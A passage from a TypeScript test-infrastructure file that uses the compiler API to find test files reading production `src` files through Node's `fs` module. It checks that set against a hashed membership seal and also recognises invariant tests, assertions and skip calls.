      anchored = true;
      return;
    }
    if (ts.isIdentifier(node)) {
      const symbol = checker.getSymbolAtLocation(node);
      if (symbol !== undefined && !resolving.has(symbol)) {
        const initializer = staticConstInitializer(node, checker);
        if (initializer !== null) {
          resolving.add(symbol);
          visit(initializer);
          resolving.delete(symbol);
          if (anchored) return;
        }
      }
    }
    if (ts.isPropertyAccessExpression(node) && node.name.text === "url" && ts.isMetaProperty(node.expression)) {
      anchored = true;
      return;
    }
    if (
      ts.isCallExpression(node) &&
      ts.isPropertyAccessExpression(node.expression) &&
      node.expression.name.text === "cwd" &&
      ts.isIdentifier(node.expression.expression) &&
      node.expression.expression.text === "process"
    ) {
      anchored = true;
      return;
    }
    ts.forEachChild(node, visit);
  }
  visit(expression);
  return anchored;
}

/** Detect statically rooted `src` evidence that may carry paths into same-file fs reads. */
function hasProductionSourceEnumeration(sourceFile: ts.SourceFile, checker: ts.TypeChecker): boolean {
  let found = false;
  function visit(node: ts.Node): void {
    if (found) return;
    const pathExpression = ts.isCallExpression(node) || ts.isNewExpression(node) ? node : null;
    const carriesCallback =
      pathExpression?.arguments?.some(
        (argument) => ts.isArrowFunction(argument) || ts.isFunctionExpression(argument)
      ) ?? false;
    const callee = pathExpression === null ? null : unwrapStaticExpression(pathExpression.expression);
    const calleeName =
      callee === null
        ? null
        : ts.isIdentifier(callee)
          ? callee.text
          : ts.isPropertyAccessExpression(callee)
            ? callee.name.text
            : ts.isElementAccessExpression(callee)
              ? staticStringExpressionText(callee.argumentExpression)
              : null;
    const isPathConstructor = calleeName === "join" || calleeName === "resolve";
    const carriesRootedSourceArgument =
      pathExpression?.arguments?.some(
        (argument) =>
          ts.isExpression(argument) &&
          namesProductionSourcePath(argument, checker) &&
          hasProductionSourceRootAnchor(argument, checker)
      ) ?? false;
    if (
      pathExpression !== null &&
      !carriesCallback &&
      (carriesRootedSourceArgument ||
        (isPathConstructor &&
          namesProductionSourcePath(pathExpression, checker) &&
          hasProductionSourceRootAnchor(pathExpression, checker)))
    ) {
      found = true;
      return;
    }
    ts.forEachChild(node, visit);
  }
  visit(sourceFile);
  return found;
}

/**
 * Derive the fail-closed source-reader candidate class from authentic fs reads
 * plus direct/path-resolved or conservative same-file rooted `src` evidence.
 * Raw/helper mutation discovery deliberately does not participate in
 * membership: every candidate file is handed to the complete repository
 * mutation oracle, so extracted, destructured, reflective, and future mutation
 * spellings cannot evade inventory by evading a second narrower detector here.
 */
function sourceReaderCandidateFacts(filename: string, source: string): SourceReaderCandidateFacts {
  const { checker, sourceFile } = bindOracleSource(filename, source);
  const directReaders = new Set<ts.Symbol>();
  const fsContainers = new Set<ts.Symbol>();
  const createRequireFactories = new Set<ts.Symbol>();
  const nodeModuleContainers = new Set<ts.Symbol>();
  // A12-6-N2 — `fs` and `fs/promises` are the legacy spellings of the same two
  // modules, and the census must not be blind to them. `node:fs` is the
  // callback API and `node:fs/promises` the promise API; `fs` and
  // `fs/promises` are the same two under their pre-`node:` names.
  const fsCallbackModules: readonly string[] = ["node:fs", "fs"];
  const fsPromiseModules: readonly string[] = ["node:fs/promises", "fs/promises"];
  // A12-6-N4 — the read surface was `readFile`/`readFileSync` only, so
  // `readSync` and `createReadStream` read files without being recognised.
  const fsReaderMembers: readonly string[] = ["readFile", "readFileSync", "readSync", "createReadStream"];
  const assignmentSources = new Map<ts.Symbol, ts.Expression[]>();
  const destructuringSources = new Map<
    ts.Symbol,
    Array<{ readonly keys: readonly string[]; readonly owner: ts.Expression }>
  >();
  const methodResolver = computedMethodResolver(checker);
  const operationResolver = reflectiveOperationResolver(sourceFile, checker, methodResolver);
  const addSymbol = (target: Set<ts.Symbol>, identifier: ts.Identifier): void => {
    const symbol = checker.getSymbolAtLocation(identifier);
    if (symbol !== undefined) target.add(symbol);
  };
  const assignmentPropertyKey = (name: ts.PropertyName): string | null => {
    if (!ts.isComputedPropertyName(name)) return staticPropertyText(name);
    const resolution = methodResolver.resolve(name.expression);
    return !resolution.hasUnknown && resolution.values.size === 1 ? ([...resolution.values][0] ?? null) : null;
  };
  const collectDestructuringAssignmentSources = (
    pattern: ts.ObjectLiteralExpression,
    owner: ts.Expression,
    prefix: readonly string[] = []
  ): void => {
    for (const property of pattern.properties) {
      if (ts.isShorthandPropertyAssignment(property)) {
        const symbol =
          checker.getShorthandAssignmentValueSymbol(property) ?? checker.getSymbolAtLocation(property.name);
        if (symbol === undefined) continue;
        const sources = destructuringSources.get(symbol) ?? [];
        sources.push({ keys: [...prefix, property.name.text], owner });
        destructuringSources.set(symbol, sources);
        continue;
      }
      if (!ts.isPropertyAssignment(property)) continue;
      const key = assignmentPropertyKey(property.name);
      if (key === null) continue;
      const target = flatAssignmentTarget(property.initializer)?.target;
      if (target !== undefined) {
        const symbol = checker.getSymbolAtLocation(target);
        if (symbol === undefined) continue;
        const sources = destructuringSources.get(symbol) ?? [];
        sources.push({ keys: [...prefix, key], owner });
        destructuringSources.set(symbol, sources);
        continue;
      }
      const nested = unwrapStaticExpression(property.initializer);
      if (ts.isObjectLiteralExpression(nested)) {
        collectDestructuringAssignmentSources(nested, owner, [...prefix, key]);
      }
    }
  };
  function collectAssignmentSources(node: ts.Node): void {
    if (ts.isBinaryExpression(node) && isAliasAssignmentToken(node.operatorToken.kind)) {
      const left = unwrapStaticExpression(node.left);
      if (ts.isIdentifier(left)) {
        const symbol = checker.getSymbolAtLocation(left);
        if (symbol !== undefined) {
          const sources = assignmentSources.get(symbol) ?? [];
          sources.push(node.right);
          assignmentSources.set(symbol, sources);
        }
      } else if (node.operatorToken.kind === ts.SyntaxKind.EqualsToken && ts.isObjectLiteralExpression(left)) {
        collectDestructuringAssignmentSources(left, node.right);
      }
    }
    ts.forEachChild(node, collectAssignmentSources);
  }
  collectAssignmentSources(sourceFile);

  for (const statement of sourceFile.statements) {
    if (!ts.isImportDeclaration(statement) || !ts.isStringLiteral(statement.moduleSpecifier)) continue;
    const moduleName = statement.moduleSpecifier.text;
    const clause = statement.importClause;
    if (clause === undefined || clause.isTypeOnly) continue;
    if (moduleName === "node:module") {
      if (clause.name !== undefined) addSymbol(nodeModuleContainers, clause.name);
      const bindings = clause.namedBindings;
      if (bindings !== undefined && ts.isNamespaceImport(bindings)) {
        addSymbol(nodeModuleContainers, bindings.name);
      } else if (bindings !== undefined && ts.isNamedImports(bindings)) {
        for (const element of bindings.elements) {
          if (element.isTypeOnly) continue;
          const importedName = element.propertyName?.text ?? element.name.text;
          if (importedName === "createRequire") addSymbol(createRequireFactories, element.name);
        }
      }
      continue;
    }
    const isFsCallbackModule = fsCallbackModules.includes(moduleName);
    if (!isFsCallbackModule && !fsPromiseModules.includes(moduleName)) continue;
    if (clause.name !== undefined) addSymbol(fsContainers, clause.name);
    const bindings = clause.namedBindings;
    if (bindings === undefined) continue;
    if (ts.isNamespaceImport(bindings)) {
      addSymbol(fsContainers, bindings.name);
      continue;
    }
    for (const element of bindings.elements) {
      if (element.isTypeOnly) continue;
      const importedName = element.propertyName?.text ?? element.name.text;
      if (fsReaderMembers.includes(importedName)) {
        addSymbol(directReaders, element.name);
      } else if (isFsCallbackModule && importedName === "promises") {
        addSymbol(fsContainers, element.name);
      }
    }
  }

  const symbolIsIn = (identifier: ts.Identifier, symbols: ReadonlySet<ts.Symbol>): boolean => {
    const symbol = checker.getSymbolAtLocation(identifier);
    return symbol !== undefined && symbols.has(symbol);
  };
  const variableValueSources = (identifier: ts.Identifier): readonly ts.Expression[] => {
    const symbol = checker.getSymbolAtLocation(identifier);
    if (symbol === undefined || symbol.declarations?.length !== 1) return [];
    const declaration = symbol.declarations[0];
    if (declaration === undefined || !ts.isVariableDeclaration(declaration) || !ts.isIdentifier(declaration.name)) {
      return assignmentSources.get(symbol) ?? [];
    }
    const sources: ts.Expression[] = [];
    if (declaration.initializer !== undefined) sources.push(declaration.initializer);
    sources.push(...(assignmentSources.get(symbol) ?? []));
    return sources;
  };
  const bindingElementProjection = (
    identifier: ts.Identifier
  ): { readonly keys: readonly string[]; readonly owner: ts.Expression } | null => {
    const symbol = checker.getSymbolAtLocation(identifier);
    if (symbol === undefined || symbol.declarations?.length !== 1) return null;
    let declaration = symbol.declarations[0];
    if (
      declaration === undefined ||
      !ts.isBindingElement(declaration) ||
      !ts.isObjectBindingPattern(declaration.parent)
    ) {
      return null;
    }
    const keys: string[] = [];
    while (ts.isBindingElement(declaration) && ts.isObjectBindingPattern(declaration.parent)) {
      const propertyName = declaration.propertyName ?? (ts.isIdentifier(declaration.name) ? declaration.name : null);
      if (propertyName === null) return null;
      const key = assignmentPropertyKey(propertyName);
      if (key === null) return null;
      keys.unshift(key);
      const owner = declaration.parent.parent;
      if (ts.isVariableDeclaration(owner)) {
        return owner.initializer === undefined ? null : { keys, owner: owner.initializer };
      }
      if (!ts.isBindingElement(owner)) return null;
      declaration = owner;
    }
    return null;
  };
  function isCreateRequireFactory(expression: ts.Expression, resolving: ReadonlySet<ts.Symbol> = new Set()): boolean {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return (
        isCreateRequireFactory(current.whenTrue, resolving) || isCreateRequireFactory(current.whenFalse, resolving)
      );
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result !== undefined && isCreateRequireFactory(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return isCreateRequireFactory(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return isCreateRequireFactory(current.left, resolving) || isCreateRequireFactory(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      return (
        isCreateRequireFactory(current.right, resolving) ||
        (current.operatorToken.kind !== ts.SyntaxKind.EqualsToken && isCreateRequireFactory(current.left, resolving))
      );
    }
    if (ts.isIdentifier(current)) {
      if (symbolIsIn(current, createRequireFactories)) return true;
      const symbol = checker.getSymbolAtLocation(current);
      if (symbol === undefined || resolving.has(symbol)) return false;
      const nextResolving = new Set([...resolving, symbol]);
      return variableValueSources(current).some((sourceExpression) =>
        isCreateRequireFactory(sourceExpression, nextResolving)
      );
    }
    if (ts.isCallExpression(current)) {
      const callee = unwrapStaticExpression(current.expression);
      if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
        const invocations = ts.isPropertyAccessExpression(callee)
          ? new Set([callee.name.text])
          : methodResolver.resolve(callee.argumentExpression).values;
        return invocations.has("bind") && isCreateRequireFactory(callee.expression, resolving);
      }
    }
    if (ts.isPropertyAccessExpression(current) || ts.isElementAccessExpression(current)) {
      const members = ts.isPropertyAccessExpression(current)
        ? new Set([current.name.text])
        : methodResolver.resolve(current.argumentExpression).values;
      return members.has("createRequire") && isNodeModuleContainer(current.expression, resolving);
    }
    return false;
  }

  function isNodeModuleContainer(expression: ts.Expression, resolving: ReadonlySet<ts.Symbol> = new Set()): boolean {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return isNodeModuleContainer(current.whenTrue, resolving) || isNodeModuleContainer(current.whenFalse, resolving);
    }
    if (ts.isIdentifier(current)) {
      if (symbolIsIn(current, nodeModuleContainers)) return true;
      const symbol = checker.getSymbolAtLocation(current);
      if (symbol === undefined || resolving.has(symbol)) return false;
      const nextResolving = new Set([...resolving, symbol]);
      return variableValueSources(current).some((sourceExpression) =>
        isNodeModuleContainer(sourceExpression, nextResolving)
      );
    }
    if (!ts.isCallExpression(current)) return false;
    const moduleArgument = current.arguments[0];
    return (
      moduleArgument !== undefined &&
      ts.isStringLiteral(moduleArgument) &&
      moduleArgument.text === "node:module" &&
      (isNodeRequireFunction(current.expression) || isGetBuiltinModuleFunction(current.expression))
    );
  }

  function isNodeRequireFunction(expression: ts.Expression, resolving: ReadonlySet<ts.Symbol> = new Set()): boolean {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return isNodeRequireFunction(current.whenTrue, resolving) || isNodeRequireFunction(current.whenFalse, resolving);
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result !== undefined && isNodeRequireFunction(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return isNodeRequireFunction(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return isNodeRequireFunction(current.left, resolving) || isNodeRequireFunction(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      return (
        isNodeRequireFunction(current.right, resolving) ||
        (current.operatorToken.kind !== ts.SyntaxKind.EqualsToken && isNodeRequireFunction(current.left, resolving))
      );
    }
    if (ts.isIdentifier(current)) {
      const runtimeSymbol = runtimeValueSymbolAt(checker, current);
      if (
        current.text === "require" &&
        runtimeSymbol === undefined &&
        !hasTopLevelLexicalValueBinding(sourceFile, "require")
      ) {
        return true;
      }
      const symbol = checker.getSymbolAtLocation(current);
      if (symbol === undefined || resolving.has(symbol)) return false;
      const nextResolving = new Set([...resolving, symbol]);
      return variableValueSources(current).some((sourceExpression) =>
        isNodeRequireFunction(sourceExpression, nextResolving)
      );
    }
    if (ts.isCallExpression(current)) return isCreateRequireFactory(current.expression);
    return false;
  }

  function isGetBuiltinModuleFunction(
    expression: ts.Expression,
    resolving: ReadonlySet<ts.Symbol> = new Set()
  ): boolean {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return (
        isGetBuiltinModuleFunction(current.whenTrue, resolving) ||
        isGetBuiltinModuleFunction(current.whenFalse, resolving)
      );
    }
    if (ts.isIdentifier(current)) {
      const symbol = checker.getSymbolAtLocation(current);
      if (symbol === undefined || resolving.has(symbol)) return false;
      const nextResolving = new Set([...resolving, symbol]);
      return variableValueSources(current).some((sourceExpression) =>
        isGetBuiltinModuleFunction(sourceExpression, nextResolving)
      );
    }
    if (ts.isCallExpression(current)) {
      const callee = unwrapStaticExpression(current.expression);
      if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
        const invocations = ts.isPropertyAccessExpression(callee)
          ? new Set([callee.name.text])
          : methodResolver.resolve(callee.argumentExpression).values;
        return invocations.has("bind") && isGetBuiltinModuleFunction(callee.expression, resolving);
      }
      return false;
    }
    if (!ts.isPropertyAccessExpression(current) && !ts.isElementAccessExpression(current)) return false;
    const owner = unwrapStaticExpression(current.expression);
    if (!ts.isIdentifier(owner) || owner.text !== "process") return false;
    const runtimeSymbol = runtimeValueSymbolAt(checker, owner);
    if (runtimeSymbol !== undefined || hasTopLevelLexicalValueBinding(sourceFile, "process")) return false;
    const members = ts.isPropertyAccessExpression(current)
      ? new Set([current.name.text])
      : methodResolver.resolve(current.argumentExpression).values;
    return members.has("getBuiltinModule");
  }

  const isAuthenticModuleAcquisition = (call: ts.CallExpression, moduleName: string): boolean => {
    const moduleArgument = call.arguments[0];
    return (
      moduleArgument !== undefined &&
      ts.isStringLiteral(moduleArgument) &&
      moduleArgument.text === moduleName &&
      (isNodeRequireFunction(call.expression) ||
        isGetBuiltinModuleFunction(call.expression) ||
        // A12-6-N1 — `await import("node:fs")` acquires the module just as
        // authentically as `require` does; the classifier only knew the latter.
        call.expression.kind === ts.SyntaxKind.ImportKeyword)
    );
  };
  const isFsContainer = (expression: ts.Expression, resolving = new Set<ts.Symbol>()): boolean => {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return isFsContainer(current.whenTrue, resolving) || isFsContainer(current.whenFalse, resolving);
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result !== undefined && isFsContainer(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return isFsContainer(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return isFsContainer(current.left, resolving) || isFsContainer(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      return (
        isFsContainer(current.right, resolving) ||
        (current.operatorToken.kind !== ts.SyntaxKind.EqualsToken && isFsContainer(current.left, resolving))
      );
    }
    if (ts.isIdentifier(current)) {
      if (symbolIsIn(current, fsContainers)) return true;
      const symbol = checker.getSymbolAtLocation(current);
      if (symbol === undefined || resolving.has(symbol)) return false;
      const sources = variableValueSources(current);
      const projections = [
        ...(bindingElementProjection(current) === null ? [] : [bindingElementProjection(current)]),
        ...(destructuringSources.get(symbol) ?? [])
      ].filter(
        (projection): projection is { readonly keys: readonly string[]; readonly owner: ts.Expression } =>
          projection !== null
      );
      if (sources.length === 0 && projections.length === 0) return false;
      resolving.add(symbol);
      const result =
        sources.some((sourceExpression) => isFsContainer(sourceExpression, resolving)) ||
        projections.some(
          (projection) =>
            projection.keys.length > 0 &&
            projection.keys.every((key) => key === "promises") &&
            isFsContainer(projection.owner, resolving)
        );
      resolving.delete(symbol);
      return result;
    }
    if (ts.isCallExpression(current)) {
      return (
        isAuthenticModuleAcquisition(current, "node:fs") || isAuthenticModuleAcquisition(current, "node:fs/promises")
      );
    }
    if (ts.isPropertyAccessExpression(current) || ts.isElementAccessExpression(current)) {
      const members = ts.isPropertyAccessExpression(current)
        ? new Set([current.name.text])
        : methodResolver.resolve(current.argumentExpression).values;
      return members.has("promises") && isFsContainer(current.expression, resolving);
    }
    return false;
  };
  const isFsReader = (expression: ts.Expression, resolving = new Set<ts.Symbol>()): boolean => {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return isFsReader(current.whenTrue, resolving) || isFsReader(current.whenFalse, resolving);
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result !== undefined && isFsReader(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return isFsReader(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return isFsReader(current.left, resolving) || isFsReader(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      return (
        isFsReader(current.right, resolving) ||
        (current.operatorToken.kind !== ts.SyntaxKind.EqualsToken && isFsReader(current.left, resolving))
      );
    }
    if (ts.isIdentifier(current)) {
      if (symbolIsIn(current, directReaders)) return true;
      const symbol = checker.getSymbolAtLocation(current);
      if (symbol === undefined || resolving.has(symbol)) return false;
      const bindingProjection = bindingElementProjection(current);
      const projections = [
        ...(bindingProjection === null ? [] : [bindingProjection]),
        ...(destructuringSources.get(symbol) ?? [])
      ];
      const sources = variableValueSources(current);
      if (sources.length === 0 && projections.length === 0) return false;
      resolving.add(symbol);
      const result =
        sources.some((sourceExpression) => isFsReader(sourceExpression, resolving)) ||
        projections.some(
          (projection) =>
            projection.keys.length > 0 &&
            projection.keys.slice(0, -1).every((key) => key === "promises") &&
            (projection.keys.at(-1) === "readFile" || projection.keys.at(-1) === "readFileSync") &&
            isFsContainer(projection.owner, resolving)
        );
      resolving.delete(symbol);
      return result;
    }
    if (ts.isCallExpression(current)) {
      const callee = unwrapStaticExpression(current.expression);
      if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
        const members = ts.isPropertyAccessExpression(callee)
          ? new Set([callee.name.text])
          : methodResolver.resolve(callee.argumentExpression).values;
        return members.has("bind") && isFsReader(callee.expression, resolving);
      }
      return false;
    }
    if (!ts.isPropertyAccessExpression(current) && !ts.isElementAccessExpression(current)) return false;
    const members = ts.isPropertyAccessExpression(current)
      ? new Set([current.name.text])
      : methodResolver.resolve(current.argumentExpression).values;
    return (members.has("readFile") || members.has("readFileSync")) && isFsContainer(current.expression, resolving);
  };
  const arrayArgument = (expression: ts.Expression | undefined, index: number): ts.Expression | undefined => {
    if (expression === undefined) return undefined;
    const current = unwrapStaticExpression(expression);
    if (!ts.isArrayLiteralExpression(current)) return undefined;
    const element = current.elements[index];
    return element === undefined || ts.isOmittedExpression(element) || ts.isSpreadElement(element)
      ? undefined
      : element;
  };
  const fsReadPathArgument = (call: ts.CallExpression): ts.Expression | undefined => {
    const callee = unwrapStaticExpression(call.expression);
    if (isFsReader(callee)) return call.arguments[0];
    if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
      const invocations = ts.isPropertyAccessExpression(callee)
        ? new Set([callee.name.text])
        : methodResolver.resolve(callee.argumentExpression).values;
      if (isFsReader(callee.expression)) {
        if (invocations.has("call")) return call.arguments[1];
        if (invocations.has("apply")) return arrayArgument(call.arguments[1], 0);
        // A partially bound reader can consume its source path before the
        // eventual zero-argument invocation. Treat the bind itself as the
        // conservative read edge so source-reader membership cannot disappear.
        if (invocations.has("bind")) return call.arguments[1];
      }
    }
    if (operationResolver.resolve(call.expression).has("reflect.apply")) {
      const reader = call.arguments[0];
      if (reader !== undefined && isFsReader(reader)) return arrayArgument(call.arguments[2], 0);
    }
    return undefined;
  };

  const authenticReadCalls: Array<{ readonly call: ts.CallExpression; readonly path: ts.Expression }> = [];
  const readRecords: Array<{
    readonly call: string;
    readonly callStart: number;
    readonly owner: string;
    readonly ownerSha256: string;
  }> = [];
  const recordRead = (call: ts.CallExpression): void => {
    const owner = mutationHelperCallOwner(call);
    readRecords.push({
      call: call.getText(sourceFile),
      callStart: call.getStart(sourceFile),
      owner: owner.id,
      ownerSha256: sourceOwnerSha256(owner.id, owner.node, sourceFile)
    });
  };
  function visit(node: ts.Node): void {
    if (ts.isCallExpression(node)) {
      const sourceArgument = fsReadPathArgument(node);
      if (sourceArgument !== undefined) authenticReadCalls.push({ call: node, path: sourceArgument });
    }
    ts.forEachChild(node, visit);
  }
  visit(sourceFile);
  const enumeratesProductionSource = hasProductionSourceEnumeration(sourceFile, checker);
  for (const read of authenticReadCalls) {
    if (enumeratesProductionSource || namesProductionSourcePath(read.path, checker)) recordRead(read.call);
  }
  return {
    candidateReads: readRecords.length,
    candidateReadSha256: sha256Text(JSON.stringify(readRecords))
  };
}

function sourceReaderCandidateMembershipSha256(filenames: readonly string[]): string {
  return sha256Text(JSON.stringify([...filenames].sort()));
}

/** Require exact agreement between one derived class and its reviewed membership seal. */
function assertSourceReaderCandidateMembership(
  label: string,
  actual: ReadonlySet<string>,
  expectedFilenames: readonly string[],
  expectedSha256: string
): void {
  const expected = new Set<string>(expectedFilenames);
  const missing = expectedFilenames.filter((name) => !actual.has(name));
  const unexpected = [...actual].filter((name) => !expected.has(name)).sort();
  const actualSha256 = sourceReaderCandidateMembershipSha256([...actual]);
  if (missing.length === 0 && unexpected.length === 0 && actualSha256 === expectedSha256) {
    return;
  }
  const details: string[] = [];
  if (missing.length > 0) details.push(`missing: ${missing.join(", ")}`);
  if (unexpected.length > 0) details.push(`unexpected: ${unexpected.join(", ")}`);
  if (actualSha256 !== expectedSha256) {
    details.push(`membership sha256: expected ${expectedSha256}, found ${actualSha256}`);
  }
  throw new Error(`${label} mismatch (${details.join("; ")})`);
}

function assertSourceReaderCandidateMembershipSeal(actual: ReadonlySet<string>): void {
  assertSourceReaderCandidateMembership(
    "source-reader candidate census",
    actual,
    EXPECTED_SOURCE_READER_CANDIDATE_FILES,
    EXPECTED_SOURCE_READER_CANDIDATE_MEMBERSHIP_SHA256
  );
}

/** Derive every non-structural source-reader candidate without consulting its filename seal. */
async function collectSourceReaderCandidateFiles(): Promise<string[]> {
  const testsRoot = path.join(repoRoot, "tests");
  const structuralFiles = new Set<string>(EXPECTED_STRUCTURAL_FILES);
  const derived = new Set<string>();
  async function walk(dir: string): Promise<void> {
    const entries = await fs.readdir(dir, { withFileTypes: true });
    for (const entry of entries) {
      const full = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        await walk(full);
      } else if (entry.name.endsWith(".ts")) {
        // A12-6-N3 — the walk used to consider only `*.test.ts`, so a NEW
        // non-test helper under `tests/**` (a helper that reads and writes
        // `src/**` by itself) was enumerated by nothing: it would join no
        // inventory and be checked by no oracle. Every TypeScript file under
        // `tests/` is now enumerated, and the curated structural files are
        // still skipped below. The derived set DID grow when this landed:
        // `release-mutation-identity-audit.ts` reads `src/cli.ts`,
        // `src/cli-help.ts` and `src/server.ts`, so it joined the inventory
        // and its three identifier rewrites became reviewed ordinary
        // transforms. A future helper can no longer appear without being
        // noticed.
        const relative = path.relative(testsRoot, full).split(path.sep).join("/");
        if (structuralFiles.has(relative)) continue;
        const source = await fs.readFile(full, "utf8");
        const facts = sourceReaderCandidateFacts(relative, source);
        if (facts.candidateReads > 0) derived.add(relative);
      }
    }
  }
  await walk(testsRoot);
  assertSourceReaderCandidateMembershipSeal(derived);
  return [...derived].sort().map((name) => path.join(testsRoot, name));
}

/** Discover all structural-invariant test files: every `*-invariant.test.ts`
 *  (recursive) plus the curated EXTRA_STRUCTURAL_FILES. */
async function collectInvariantTestFiles(): Promise<string[]> {
  const testsRoot = path.join(repoRoot, "tests");
  const present = new Set<string>();
  async function walk(dir: string) {
    const entries = await fs.readdir(dir, { withFileTypes: true });
    for (const e of entries) {
      const full = path.join(dir, e.name);
      if (e.isDirectory()) await walk(full);
      else if (e.name.endsWith("-invariant.test.ts")) {
        present.add(path.relative(testsRoot, full).split(path.sep).join("/"));
      }
    }
  }
  await walk(testsRoot);
  for (const name of EXTRA_STRUCTURAL_FILES) {
    const full = path.join(testsRoot, name);
    try {
      await fs.access(full);
      present.add(name);
    } catch {
      // Exact membership below aggregates missing and unexpected paths.
    }
  }
  assertStructuralFileMembership(present);
  return [...present].sort().map((name) => path.join(testsRoot, name));
}

/** Whether an expression is `expect(...)`, `expect.soft(...)`, or `expect.poll(...)`. */
function isExpectInvocation(node: ts.Expression): boolean {
  if (!ts.isCallExpression(node)) return false;
  if (ts.isIdentifier(node.expression)) return node.expression.text === "expect";
  return (
    ts.isPropertyAccessExpression(node.expression) &&
    ts.isIdentifier(node.expression.expression) &&
    node.expression.expression.text === "expect" &&
    (node.expression.name.text === "soft" || node.expression.name.text === "poll")
  );
}

/** A matcher call must be rooted in `expect(...)`; a bare `expect(value)` is vacuous. */
function isExpectMatcherCall(node: ts.CallExpression): boolean {
  if (!ts.isPropertyAccessExpression(node.expression)) return false;
  let target: ts.Expression = node.expression.expression;
  while (
    ts.isPropertyAccessExpression(target) &&
    (target.name.text === "not" || target.name.text === "resolves" || target.name.text === "rejects")
  ) {
    target = target.expression;
  }
  return isExpectInvocation(target);
}

/** Whether an argument is a positive integer literal accepted by `expect.assertions`. */
function isPositiveIntegerLiteral(node: ts.Expression | undefined): boolean {
  if (node === undefined || !ts.isNumericLiteral(node)) return false;
  const value = Number(node.text);
  return Number.isInteger(value) && value > 0;
}

/** Return true only for executable matcher/assertion calls. */
function isAssertionCall(node: ts.Node): boolean {
  if (!ts.isCallExpression(node)) return false;
  const callee = node.expression;
  if (ts.isIdentifier(callee)) return callee.text === "assert";
  if (!ts.isPropertyAccessExpression(callee)) return false;
  if (ts.isIdentifier(callee.expression) && callee.expression.text === "assert") return true;
  if (ts.isIdentifier(callee.expression) && callee.expression.text === "expect") {
    if (callee.name.text === "fail") return true;
    if (callee.name.text === "hasAssertions") return node.arguments.length === 0;
    if (callee.name.text === "assertions") {
      return node.arguments.length === 1 && isPositiveIntegerLiteral(node.arguments[0]);
    }
  }
  return isExpectMatcherCall(node);
}

/** Match the literal booleans used by the deliberately small reachability guard. */
function isLiteralBoolean(node: ts.Expression, value: boolean): boolean {
  let current = node;
  while (
    ts.isParenthesizedExpression(current) ||
    ts.isAsExpression(current) ||
    ts.isTypeAssertionExpression(current) ||
    ts.isNonNullExpression(current) ||
    ts.isSatisfiesExpression(current)
  ) {
    current = current.expression;
  }
  return current.kind === (value ? ts.SyntaxKind.TrueKeyword : ts.SyntaxKind.FalseKeyword);
}

interface CallbackSkipBindings {
  bareNames: ReadonlySet<string>;
  receiverNames: ReadonlySet<string>;
}

/** Derive only the current test callback's syntactic context/skip bindings. */
function callbackSkipBindings(callback: ts.ArrowFunction | ts.FunctionExpression): CallbackSkipBindings {
  const receiverNames = new Set<string>();
  const bareNames = new Set<string>();
  const parameter = callback.parameters[0];
  if (parameter === undefined) return { bareNames, receiverNames };
  if (ts.isIdentifier(parameter.name)) {
    receiverNames.add(parameter.name.text);
  } else if (ts.isObjectBindingPattern(parameter.name)) {
    for (const element of parameter.name.elements) {
      if (!ts.isIdentifier(element.name)) continue;
      const propertyName = element.propertyName;
      let sourceName = element.name.text;
      if (propertyName !== undefined && (ts.isIdentifier(propertyName) || ts.isStringLiteralLike(propertyName))) {
        sourceName = propertyName.text;
      } else if (
        propertyName !== undefined &&
        ts.isComputedPropertyName(propertyName) &&
        ts.isStringLiteralLike(propertyName.expression)
      ) {
        sourceName = propertyName.expression.text;
      }
      if (sourceName === "skip") bareNames.add(element.name.text);
    }
  }
  return { bareNames, receiverNames };
}

/** Recognize `ctx.skip()` or a destructured `skip()` from this callback only. */
function isCallbackSkipCall(node: ts.Node, bindings: CallbackSkipBindings): boolean {
  if (!ts.isCallExpression(node)) return false;
  const callee = node.expression;
  return (
    (ts.isIdentifier(callee) && bindings.bareNames.has(callee.text)) ||
    (ts.isPropertyAccessExpression(callee) &&
      callee.name.text === "skip" &&
      ts.isIdentifier(callee.expression) &&
      bindings.receiverNames.has(callee.expression.text)) ||
    (ts.isElementAccessExpression(callee) &&
      ts.isIdentifier(callee.expression) &&
      bindings.receiverNames.has(callee.expression.text) &&
      callee.argumentExpression !== undefined &&
      ts.isStringLiteralLike(callee.argumentExpression) &&
      callee.argumentExpression.text === "skip")
  );
}

